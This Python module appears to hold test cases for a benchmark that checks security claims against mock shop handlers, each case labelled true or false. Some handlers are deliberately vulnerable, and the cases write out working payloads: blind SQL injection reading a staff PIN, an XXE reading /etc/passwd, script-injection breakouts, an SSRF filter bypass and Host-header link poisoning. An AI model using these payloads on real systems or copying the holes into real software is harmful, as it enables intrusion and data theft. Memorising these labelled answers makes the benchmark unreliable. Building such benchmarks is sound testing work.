"""
A fourth set of claims with a known answer, for the proof benchmark
(`app.bench.proofing`).

It was written without looking at how the gate decides and without running
it. The false claims are mistakes of reading: a feature taken for a flaw, a
control that differs in more than one thing, an answer that promises more
than was done. Some of the true ones are proven by an error, an order or a
hash rather than by a page of somebody else's data.
"""

import asyncio
import base64
import hashlib
import hmac
import ipaddress
import posixpath
import re
import sqlite3
import time

from typing import Any, Dict, Optional, Tuple
from urllib.parse import urlsplit

from aiohttp import web

from app.bench.proof_cases import get, page, plain, proof, slower, status, word
from app.bench.proof_cases_independent import CALLBACK, escaped, fields_of, form, mark, noisy, post
from app.bench.proof_cases_second import SECRET, XML, bearer, packed, signed, unpacked
from app.bench.proofing import Outside, ProofCase
from app.bench.serving import BODY_TEXT, Handler, Served


PASSWD = 'root:x:0:0:root:/root:/bin/bash\nshop:x:1000:1000::/srv/shop:/usr/sbin/nologin\n'


def pass_for(who: str, until: int) -> str:
    """
    A correctly signed token that is good until the given time.
    """

    head = f'{packed({"alg": "HS256", "typ": "JWT"})}.{packed({"sub": who, "exp": until})}'

    return f'{head}.{base64.urlsafe_b64encode(hmac.new(SECRET, head.encode(), hashlib.sha256).digest()).decode().rstrip("=")}'


def code_for(address: str) -> str:
    return hashlib.md5(address.encode()).hexdigest()


def sums_in_search(_outside: Outside) -> Handler:
    """
    The search box works out simple sums, as many do. Everything around
    the sum is dropped; there is no template.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        text = request.query.get('q', '')
        found = re.search(r'(\d{1,6})\s*([*+-])\s*(\d{1,6})', text)

        if found is None:
            return noisy(served, f'<h1>Search</h1><p>Nothing found for {escaped(text)}</p>')

        left, sign, right = int(found.group(1)), found.group(2), int(found.group(3))
        result = left * right if sign == '*' else left + right if sign == '+' else left - right

        return noisy(served, f'<h1>Search</h1><p class="sum">= {result}</p><p>Nothing found for {escaped(text)}</p>')

    return answer


def numbered_columns(_outside: Outside) -> Handler:
    """
    The sort field is the number of a column in a fixed list of five. The
    list is sorted in the application.
    """

    columns = ['name', 'price', 'colour', 'weight', 'stock']
    rows = [
        {'name': 'Bench', 'price': 90, 'colour': 'green', 'weight': 21, 'stock': 4},
        {'name': 'Lamp', 'price': 40, 'colour': 'black', 'weight': 2, 'stock': 11},
        {'name': 'Vase', 'price': 15, 'colour': 'white', 'weight': 3, 'stock': 7},
    ]

    def answer(served: Served, request: web.Request) -> web.Response:
        choice = request.query.get('sort', '1')

        if choice not in {str(number) for number in range(1, len(columns) + 1)}:
            return web.json_response({'error': f'Unknown column {choice[:40]} in sort order', 'request': mark(served)}, status=400)

        name = columns[int(choice) - 1]

        return web.json_response({'items': sorted(rows, key=lambda row: row[name]), 'request': mark(served)})

    return answer


def webhook_tester(outside: Outside) -> Handler:
    """
    Sends a test event to the address a customer enters, which is what it
    is for. An address that leads into the own network is refused.
    """

    def inside(host: str) -> bool:
        try:
            return not ipaddress.ip_address(host).is_global

        except ValueError:
            return not re.fullmatch(r'([a-z0-9-]+\.)+[a-z]{2,}', host) or host.endswith(('.internal', '.local', '.localhost'))

    def answer(served: Served, request: web.Request) -> web.Response:
        host = urlsplit(str(fields_of(request).get('url', ''))).hostname or ''

        if inside(host):
            return web.json_response({'error': 'this address is not allowed', 'request': mark(served)}, status=422)

        if host == 'callbacks.test':
            outside.call_back(0.25)

        return web.json_response({'state': 'test event sent', 'request': mark(served)}, status=202)

    return answer


def draft_editor(_outside: Outside) -> Handler:
    """
    Puts the draft back into the text area, where markup is only text. The
    one thing that could end the text area, `</`, is escaped.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        draft = request.query.get('draft', '').replace('&', '&amp;').replace('</', '&lt;/')

        return noisy(served, f'<h1>Write to us</h1><form method="post"><textarea name="draft" rows="8">{draft}</textarea><button>Send</button></form>')

    return answer


def price_quote(_outside: Outside) -> Handler:
    """
    The quote multiplies whatever it gets. An order needs one at least.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        if 'session' not in request.cookies:
            return web.json_response({'error': 'sign in first'}, status=401)

        try:
            count = int(fields_of(request).get('count', 1))

        except (TypeError, ValueError):
            return web.json_response({'error': 'count is not a number'}, status=400)

        if request.path == '/api/quote':
            return web.json_response({'item': 'chair', 'count': count, 'total': count * 40, 'request': mark(served)})

        if request.path != '/api/orders' or request.method != 'POST':
            return web.json_response({'error': 'not found'}, status=404)

        if count < 1:
            return web.json_response({'error': 'count must be 1 or more', 'request': mark(served)}, status=422)

        return web.json_response({'order': mark(served), 'charged': count * 40}, status=201)

    return answer


def same_refusal(_outside: Outside) -> Handler:
    """
    Every address gets the same refusal, known or not. What is not an
    address at all is turned away before that.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        fields = fields_of(request)

        if not re.fullmatch(r'[^@\s]+@[^@\s]+\.[a-z]+', str(fields.get('email', ''))):
            return web.json_response({'error': 'validation_failed', 'field': 'email', 'request': mark(served)}, status=422)

        if fields.get('email') == 'ann@shop.test' and fields.get('password') == 'example-only':
            return web.json_response({'name': 'Ann'})

        return web.json_response({'error': 'invalid_password', 'request': mark(served)}, status=401)

    return answer


def offers_for_guests(_outside: Outside) -> Handler:
    """
    The offers are for everybody. An expired token makes its bearer a guest
    there; the orders refuse it.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path == '/api/login':
            return web.json_response({'token': pass_for('7', int(time.time()) + 3600)})

        token = bearer(request)

        if token and not signed(token):
            return web.json_response({'error': 'malformed token', 'request': mark(served)}, status=401)

        valid = bool(token) and unpacked(token.split('.')[1]).get('exp', 0) > time.time()

        if request.path == '/api/offers':
            return web.json_response({'offers': [{'item': 'Garden chair', 'price': 36}, {'item': 'Lamp', 'price': 31}], 'request': mark(served)})

        if not valid:
            return web.json_response({'error': 'token expired' if token else 'sign in first', 'request': mark(served)}, status=401)

        return web.json_response({'orders': [{'id': 7001, 'total': 90}], 'request': mark(served)})

    return answer


def account_page(who: str) -> str:
    name = {'7': 'ann', '8': 'ben'}.get(who, f'customer{who}')

    return f'<html><body><h1>Your account</h1><p>{name}@shop.test</p><p>4 Garden Lane</p></body></html>'


def private_cache(_outside: Outside) -> Handler:
    """
    Keeps what looks like a style sheet, separately for every session.
    """

    kept: Dict[Tuple[str, str], str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        who = request.cookies.get('session')

        if who is None:
            return page('Sign in', 401, X_Cache='BYPASS', X_Request_Id=mark(served))

        if not request.path.endswith('.css'):
            return page(account_page(who), X_Cache='BYPASS', X_Request_Id=mark(served), Vary='Cookie')

        hit = (who, request.path) in kept
        text = kept.setdefault((who, request.path), account_page(who))

        return page(text, X_Cache='HIT' if hit else 'MISS', X_Request_Id=mark(served), Vary='Cookie')

    return answer


def word_by_word(_outside: Outside) -> Handler:
    """
    Reads the text character by character at an even pace, whatever the
    characters are. There is no pattern.
    """

    pauses = [0.02, 0.07, 0.04]

    async def answer(served: Served, request: web.Request) -> web.Response:
        text = str(fields_of(request).get('company', ''))[:4000]
        await asyncio.sleep(pauses[served.count() % len(pauses)] + len(text) * 0.0003)

        return web.json_response({'valid': text.replace(' ', '').isalnum(), 'request': mark(served)})

    return answer


def masked_settings(request: web.Request) -> web.Response:
    """
    Lists the names of the settings and hides the values of the secret ones.
    """

    if request.path != '/actuator/env':
        return web.json_response({'status': 404, 'error': 'Not Found', 'path': request.path}, status=404)

    return web.json_response({'activeProfiles': ['prod'], 'propertySources': [{'name': 'application.properties', 'properties': {
        'server.port':                {'value': '8080'},
        'spring.datasource.username': {'value': '******'},
        'spring.datasource.password': {'value': '******'},
    }}]})


def address_book(_outside: Outside) -> Handler:
    """
    Deletes only what belongs to the caller, and answers the same whether
    or not there was something to delete.
    """

    book = {'21': '7', '31': '8', '32': '8'}

    def answer(served: Served, request: web.Request) -> web.Response:
        who = request.cookies.get('session')
        number = posixpath.basename(request.path)

        if who is None:
            return web.json_response({'error': 'sign in first'}, status=401)

        if request.method == 'GET':
            return web.json_response({'addresses': [int(key) for key, owner in book.items() if owner == who], 'request': mark(served)})

        if not number.isdigit():
            return web.json_response({'error': 'bad address number', 'request': mark(served)}, status=400)

        if request.method == 'DELETE' and book.get(number) == who:
            del book[number]

        return web.json_response({'status': 'deleted', 'request': mark(served)})

    return answer


def pilot_group(_outside: Outside) -> Handler:
    """
    Customer 7 is in the pilot group of the new reports. The address plays
    no part in it.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        who = request.cookies.get('session')

        if who is None:
            return noisy(served, 'Sign in', 401)

        if who == '7':
            return noisy(served, '<h1>Reports</h1><p>New: spending by month</p><p>March 120, April 90</p>')

        return noisy(served, '<h1>Reports</h1><p>Your reports will be here soon</p>')

    return answer


def sorted_by_request(_outside: Outside) -> Handler:
    """
    Puts the sort field into ORDER BY as it comes.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        database = sqlite3.connect(':memory:')

        try:
            database.executescript("""
                CREATE TABLE items (name TEXT, price INTEGER);
                CREATE TABLE staff (name TEXT, pin TEXT);
                INSERT INTO items VALUES ('Lamp', 40), ('Bench', 90), ('Vase', 15);
                INSERT INTO staff VALUES ('maya', '7304');
            """)
            rows = database.execute(f'SELECT name FROM items ORDER BY {request.query.get("sort", "name")}').fetchall()

        except sqlite3.Error:
            return web.json_response({'error': 'cannot sort by this', 'request': mark(served)}, status=400)

        finally:
            database.close()

        return web.json_response({'items': [row[0] for row in rows], 'request': mark(served)})

    return answer


def forgotten_password(_outside: Outside) -> Handler:
    """
    Builds the link in the message from X-Forwarded-Host. Messages can be
    read in the message centre of the customer they went to.
    """

    messages: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.method == 'POST' and request.path == '/forgot':
            number = mark(served)
            host = request.headers.get('X-Forwarded-Host', 'shop.test')
            messages[number] = f'Choose a new password: https://{host}/reset/{hashlib.sha256(number.encode()).hexdigest()[:20]}'

            return web.json_response({'state': 'sent', 'message': number}, status=202)

        if request.cookies.get('session') != '7':
            return web.json_response({'error': 'not your messages'}, status=403)

        text = messages.get(posixpath.basename(request.path))

        return web.json_response({'to': 'ann@shop.test', 'text': text} if text else {'error': 'no such message'}, status=200 if text else 404)

    return answer


def picture_proxy(_outside: Outside) -> Handler:
    """
    Refuses the usual spellings of its own network and fetches the rest,
    an address written as one number among them.
    """

    def leads_to(host: str) -> Optional[str]:
        try:
            return str(ipaddress.ip_address(int(host) if host.isdigit() else host))

        except ValueError:
            return None

    def answer(served: Served, request: web.Request) -> web.Response:
        parts = urlsplit(request.query.get('src', ''))
        host = parts.hostname or ''

        if host == 'localhost' or host.startswith(('127.', '10.', '192.168.', '169.254.')):
            return web.json_response({'error': 'address not allowed', 'request': mark(served)}, status=403)

        if leads_to(host) != '127.0.0.1' or parts.port != 9100:
            return web.json_response({'error': 'could not be fetched', 'request': mark(served)}, status=502)

        return web.Response(text=f'# HELP db_pool_connections Open connections\ndb_pool_connections{{db="orders"}} {5 + served.count() % 4}\n')

    return answer


def search_script(_outside: Outside) -> Handler:
    """
    Writes the search into a script between single quotes, and escapes
    everything but those.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        text = escaped(request.query.get('q', '')).replace('\\', '\\\\')

        return noisy(served, f"<h1>Search</h1><div id=\"list\"></div><script>var q = '{text}'; load(q);</script>")

    return answer


def wallets(_outside: Outside) -> Handler:
    """
    A transfer checks that there is enough in the wallet, and not that the
    amount is above zero.
    """

    held: Dict[str, int] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        if 'session' not in request.cookies:
            return web.json_response({'error': 'sign in first'}, status=401)

        if request.method == 'POST' and request.path == '/api/wallets':
            held[mark(served)] = 100

            return web.json_response({'wallet': list(held)[-1], 'balance': 100}, status=201)

        fields = fields_of(request)
        wallet = str(fields.get('from')) if request.method == 'POST' else posixpath.basename(request.path)

        if wallet not in held:
            return web.json_response({'error': 'no such wallet'}, status=404)

        if request.method == 'POST':
            amount = int(fields.get('amount', 0))

            if amount > held[wallet]:
                return web.json_response({'error': 'not enough points'}, status=409)

            held[wallet] -= amount

            return web.json_response({'state': 'done', 'request': mark(served)})

        return web.json_response({'wallet': wallet, 'balance': held[wallet], 'request': mark(served)})

    return answer


def guessable_code(_outside: Outside) -> Handler:
    """
    The code in a reset link is the MD5 of the address it is for.
    """

    codes = {code_for(address): address for address in ('ann@shop.test', 'ben@shop.test')}

    def answer(served: Served, request: web.Request) -> web.Response:
        address = codes.get(request.query.get('code', ''))

        if address is None:
            return noisy(served, '<p>This link is not valid</p>', 404)

        return noisy(served, f'<h1>New password for {address}</h1><form method="post"><input type="password" name="new"></form>')

    return answer


def for_the_office(_outside: Outside) -> Handler:
    """
    Takes the address of the caller from X-Forwarded-For, whoever sent it.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        caller = request.headers.get('X-Forwarded-For', '203.0.113.50').split(',')[0].strip()

        if caller != '127.0.0.1':
            return noisy(served, '<p>Only from the server itself</p>', 403)

        return noisy(served, f'<h1>Server status</h1><p>Workers busy: {2 + served.count() % 5}</p><p>GET /reset?code=... 198.51.100.4</p>')

    return answer


def name_check(_outside: Outside) -> Handler:
    """
    Tells whoever asks whether an address has an account.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.query.get('email') in {'ann@shop.test', 'ben@shop.test'}:
            return web.json_response({'error': 'address is taken', 'request': mark(served)}, status=409)

        return web.json_response({'free': True, 'request': mark(served)})

    return answer


def public_cache(_outside: Outside) -> Handler:
    """
    Any address below /account shows the account, and what ends like a style
    sheet is kept for everybody.
    """

    kept: Dict[str, str] = {}

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.path in kept:
            return page(kept[request.path], X_Cache='HIT', X_Request_Id=mark(served))

        who = request.cookies.get('session')

        if who is None:
            return page('Sign in', 401, X_Cache='MISS', X_Request_Id=mark(served))

        if request.path.endswith('.css'):
            kept[request.path] = account_page(who)

        return page(account_page(who), X_Cache='MISS', X_Request_Id=mark(served))

    return answer


def download_links(_outside: Outside) -> Handler:
    """
    A download link is signed, but the signature covers only the time it
    ends and not the name of the file.
    """

    files = {'invoice-7.txt': ('7', 'Invoice 7, ann@shop.test, total 90'), 'invoice-8.txt': ('8', 'Invoice 8, ben@shop.test, total 310')}

    def signature(until: str) -> str:
        return hmac.new(SECRET, until.encode(), hashlib.sha256).hexdigest()

    def answer(served: Served, request: web.Request) -> web.Response:
        if request.method == 'POST':
            owner, _ = files.get(str(fields_of(request).get('file')), ('', ''))

            if not owner or owner != request.cookies.get('session'):
                return web.json_response({'error': 'not your file'}, status=403)

            until = str(int(time.time()) + 600)

            return web.json_response({'until': until, 'signature': signature(until)}, status=201)

        until = request.query.get('until', '')
        name = posixpath.basename(request.path)

        if not hmac.compare_digest(request.query.get('signature', '').encode(), signature(until).encode()) or int(until) < time.time():
            return web.json_response({'error': 'link is not valid', 'request': mark(served)}, status=403)

        return web.Response(text=files[name][1]) if name in files else web.json_response({'error': 'no such file'}, status=404)

    return answer


def drawing_title(_outside: Outside) -> Handler:
    """
    Reads the title of an uploaded drawing with a parser that resolves
    entities, those that name a file included.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        text = request.get(BODY_TEXT, '')
        found = re.search(r'<title>([^<]*)</title>', text)
        title = found.group(1) if found else 'untitled'

        for name, system, value in re.findall(r'<!ENTITY\s+(\w+)\s+(SYSTEM\s+)?"([^"]*)"', text):
            title = title.replace(f'&{name};', ({'file:///etc/passwd': PASSWD}.get(value, '') if system else value))

        return web.json_response({'state': 'stored', 'title': title, 'request': mark(served)}, status=201)

    return answer


def printed_invoice(outside: Outside) -> Handler:
    """
    The note is put into the page that a browser on the server prints, as it
    was written. Pictures in it are loaded.
    """

    def answer(served: Served, request: web.Request) -> web.Response:
        if re.search(r'<img[^>]+src="?http://callbacks\.test/', form(request).get('note', '')):
            outside.call_back([0.3, 0.15][served.count() % 2])

        return web.json_response({'state': 'printing', 'job': mark(served)}, status=202)

    return answer


CASES: Tuple[ProofCase, ...] = (
    ProofCase(
        'sum-in-the-search', 'The q parameter is evaluated as a template', False, 'The search box works out sums, with braces around them or not; nothing else is evaluated.',
        proof(get('/search?q=%7B%7B1337*7%7D%7D'), get('/search?q=%7B%7B1337%7D%7D'), status(200), word('9359')), sums_in_search,
    ),
    ProofCase(
        'sixth-of-five', 'The sort parameter goes into ORDER BY and is open to SQL injection', False, 'It is a number in a fixed list of five columns; the sixth is refused by the application, and so is any SQL.',
        proof(get('/api/products?sort=6'), get('/api/products?sort=5'), status(400), {'type': 'regex', 'regex': ['(?i)unknown column']}), numbered_columns,
    ),
    ProofCase(
        'calls-who-it-should', 'The webhook test lets a customer reach services inside the network of the server', False, 'Calling an address of the customer is its purpose; addresses inside the network are refused.',
        proof(
            post('/api/webhooks/test', account='7', body_json={'url': CALLBACK}), post('/api/webhooks/test', account='7', body_json={'url': 'http://example.test/hook'}), {'type': 'callback', 'callback': '$token'},
        ), webhook_tester,
    ),
    ProofCase(
        'inside-the-text-area', 'The draft parameter is open to script injection', False, 'The markup stands in a text area, where it is text, and the end tag that would close it is escaped.',
        proof(get('/contact?draft=%3Csvg%20onload%3Dalert(6127)%3E'), get('/contact?draft=hello'), status(200), word('<svg onload=alert(6127)>')), draft_editor,
    ),
    ProofCase(
        'only-a-quote', 'A customer is paid for ordering a negative number of chairs', False, 'The quote multiplies any number and binds nobody; an order with less than one is refused.',
        proof(
            post('/api/quote', account='7', body_json={'item': 'chair', 'count': -3}), post('/api/quote', account='7', body_json={'item': 'chair', 'count': 3}), status(200), word('"total": -120'),
        ), price_quote,
    ),
    ProofCase(
        'not-an-address', 'The sign-in tells which addresses have an account', False, 'All addresses get this answer, known or not. The control is refused because it is no address.',
        proof(
            post('/api/login', account='none', body_json={'email': 'ann@shop.test', 'password': 'guess'}), post('/api/login', account='none', body_json={'email': 'nobody4471', 'password': 'guess'}),
            status(401), word('invalid_password'),
        ), same_refusal,
    ),
    ProofCase(
        'taken-for-a-guest', 'The API still accepts tokens that have expired', False, 'The offers are open to everybody, without a token as well; where a sign-in is needed the expired token is refused.',
        proof(
            get('/api/offers', account='none', headers={'Authorization': f'Bearer {pass_for("7", 1700000000)}'}), get('/api/offers', account='none', headers={'Authorization': 'Bearer abc.def.ghi'}),
            status(200), word('"offers"'),
        ), offers_for_guests,
    ),
    ProofCase(
        'kept-for-yourself', 'The cache keeps the account page and hands it to other visitors', False, 'The page is kept for the same session only; the proof never asks as somebody else.',
        proof(
            get('/account/site.css', account='7'), get('/account', account='7'), status(200), word('ann@shop.test'), {'type': 'regex', 'regex': [r'(?i)x-cache\W{1,6}hit'], 'part': 'header'},
            steps=[{'request': get('/account/site.css', account='7')}],
        ), private_cache,
    ),
    ProofCase(
        'long-text-long-wait', 'The company name is checked with a pattern that backtracks without end', False, 'The time grows evenly with the length, for any text; the control is simply short.',
        proof(post('/api/company/check', body_json={'company': 'a' * 3000 + '!'}), post('/api/company/check', body_json={'company': 'aaaa!'}), slower(0.7)), word_by_word,
    ),
    ProofCase(
        'stars-for-a-password', 'The settings page shows the password of the database to anybody', False, 'The name of the setting is there and its value is hidden.',
        proof(get('/actuator/env', account='none'), get('/actuator/none', account='none'), status(200), word('spring.datasource.password')), plain(masked_settings),
    ),
    ProofCase(
        'deleted-it-says', 'A customer deletes addresses of other customers', False, 'The answer is the same for any number; the address of the other customer is still in their list.',
        proof(
            {'method': 'DELETE', 'url': '$base/api/addresses/31', 'account': '7'}, {'method': 'DELETE', 'url': '$base/api/addresses/x31', 'account': '7'}, status(200), word('"status": "deleted"'),
        ), address_book,
    ),
    ProofCase(
        'two-changes-at-once', 'The beta parameter opens reports that are not released', False, 'Account 7 is in the pilot group and has them without the parameter; the control has another account as well.',
        proof(get('/reports?beta=1', account='7'), get('/reports', account='8'), status(200), word('spending by month')), pilot_group,
    ),
    ProofCase(
        'order-gives-it-away', 'The sort parameter runs SQL that can read the PIN of the staff', True, 'The list is sorted by name if the guess of the first digit is right and by price if it is wrong.',
        proof(
            get('/api/items?sort=CASE%20WHEN%20(SELECT%20substr(pin,1,1)%20FROM%20staff)=%277%27%20THEN%20name%20ELSE%20price%20END'),
            get('/api/items?sort=CASE%20WHEN%20(SELECT%20substr(pin,1,1)%20FROM%20staff)=%274%27%20THEN%20name%20ELSE%20price%20END'),
            status(200), word('["Bench", "Lamp", "Vase"]'),
        ), sorted_by_request,
    ),
    ProofCase(
        'link-to-elsewhere', 'X-Forwarded-Host decides where the link for a new password leads', True, 'The message that was asked for with the header has a link to the foreign host, the other one has not.',
        proof(
            get('/messages/{{poisoned}}', account='7'), get('/messages/{{normal}}', account='7'), status(200), word('https://attacker.test/reset/'),
            steps=[
                {
                    'request':    post('/forgot', account='none', headers={'X-Forwarded-Host': 'attacker.test'}, body_json={'email': 'ann@shop.test'}),
                    'extractors': [{'name': 'poisoned', 'type': 'json', 'json_path': ['message']}],
                },
                {'request': post('/forgot', account='none', body_json={'email': 'ann@shop.test'}), 'extractors': [{'name': 'normal', 'type': 'json', 'json_path': ['message']}]},
            ],
        ), forgotten_password,
    ),
    ProofCase(
        'address-as-a-number', 'The picture proxy fetches from services on the server itself', True, 'The filter knows 127.0.0.1 and not the same address written as one number.',
        proof(get('/proxy?src=http://2130706433:9100/metrics'), get('/proxy?src=http://127.0.0.1:9100/metrics'), status(200), word('db_pool_connections')), picture_proxy,
    ),
    ProofCase(
        'out-of-the-quotes', 'The q parameter runs script in the search page', True, 'A single quote ends the string in the script; a double one is escaped and does not.',
        proof(get('/search?q=%27%3Balert(7731)%3B//'), get('/search?q=%22%3Balert(7731)%3B//'), status(200), word("var q = '';alert(7731);//'")), search_script,
    ),
    ProofCase(
        'less-than-nothing', 'A customer fills their own wallet by sending a negative amount', True, 'Sending minus 500 adds 500. The second wallet sent nothing and has what it began with.',
        proof(
            get('/api/wallets/{{filled}}', account='7'), get('/api/wallets/{{untouched}}', account='7'), status(200), word('"balance": 600'),
            steps=[
                {'request': post('/api/wallets', account='7'), 'extractors': [{'name': 'filled', 'type': 'json', 'json_path': ['wallet']}]},
                {'request': post('/api/wallets', account='7'), 'extractors': [{'name': 'untouched', 'type': 'json', 'json_path': ['wallet']}]},
                {'request': post('/api/transfers', account='7', body_json={'from': '{{filled}}', 'to': 'shop', 'amount': -500})},
                {'request': post('/api/transfers', account='7', body_json={'from': '{{untouched}}', 'to': 'shop', 'amount': 0})},
            ],
        ), wallets,
    ),
    ProofCase(
        'code-from-the-address', 'The code for a new password can be worked out from the address', True, 'It is the MD5 of the address, so nobody has to read the message; the MD5 of an unknown address opens nothing.',
        proof(
            get(f'/reset?code={code_for("ben@shop.test")}', account='none'), get(f'/reset?code={code_for("nobody@shop.test")}', account='none'), status(200), word('New password for ben@shop.test'),
        ), guessable_code,
    ),
    ProofCase(
        'says-it-is-local', 'X-Forwarded-For opens the status page that is only for the server itself', True, 'The address in the header is believed; another address in it is refused.',
        proof(
            get('/server-status', account='none', headers={'X-Forwarded-For': '127.0.0.1'}), get('/server-status', account='none', headers={'X-Forwarded-For': '198.51.100.9'}), status(200), word('Workers busy'),
        ), for_the_office,
    ),
    ProofCase(
        'taken-already', 'Anybody can find out who has an account at the shop', True, 'A known address is answered with a conflict and an unknown one is free; the error is the leak.',
        proof(get('/api/register/check?email=ben@shop.test', account='none'), get('/api/register/check?email=nobody4471@shop.test', account='none'), status(409)), name_check,
    ),
    ProofCase(
        'style-sheet-with-an-address', 'The cache hands the account page of a customer to strangers', True, 'After the customer has opened an address that ends in .css, somebody without a session gets their page from it.',
        proof(
            get('/account/phm-a.css', account='none'), get('/account/phm-b.css', account='none'), status(200), word('ann@shop.test'),
            steps=[{'request': get('/account/phm-a.css', account='7')}],
        ), public_cache,
    ),
    ProofCase(
        'signature-of-another-file', 'A signed link for an own file downloads the files of others', True, 'The signature does not cover the name. The control shows that a signature is needed.',
        proof(
            get('/files/invoice-8.txt?until={{until}}&signature={{signature}}', account='7'), get(f'/files/invoice-8.txt?until={{{{until}}}}&signature={"0" * 64}', account='7'), status(200), word('ben@shop.test'),
            steps=[{
                'request':    post('/files/links', account='7', body_json={'file': 'invoice-7.txt'}),
                'extractors': [{'name': 'until', 'type': 'json', 'json_path': ['until']}, {'name': 'signature', 'type': 'json', 'json_path': ['signature']}],
            }],
        ), download_links,
    ),
    ProofCase(
        'title-from-a-file', 'An uploaded drawing reads files of the server', True, 'The entity in the title is replaced by the content of the file it names; one with a text of its own gives that text.',
        proof(
            post('/drawings', account='7', headers=XML, body='<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY t SYSTEM "file:///etc/passwd">]><svg><title>&t;</title></svg>'),
            post('/drawings', account='7', headers=XML, body='<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY t "file:///etc/passwd">]><svg><title>&t;</title></svg>'),
            status(201), {'type': 'regex', 'regex': ['root:[^:]{0,5}:0:0:']},
        ), drawing_title,
    ),
    ProofCase(
        'picture-in-the-note', 'The note on an invoice is rendered as HTML on the server, which loads what it names', True, 'A picture in the note is fetched while printing; the same address as text is not.',
        proof(
            post('/invoices/7/print', account='7', body_form={'note': f'<img src="{CALLBACK}">'}), post('/invoices/7/print', account='7', body_form={'note': f'Thank you, see {CALLBACK}'}),
            {'type': 'callback', 'callback': '$token'},
        ), printed_invoice,
    ),
)
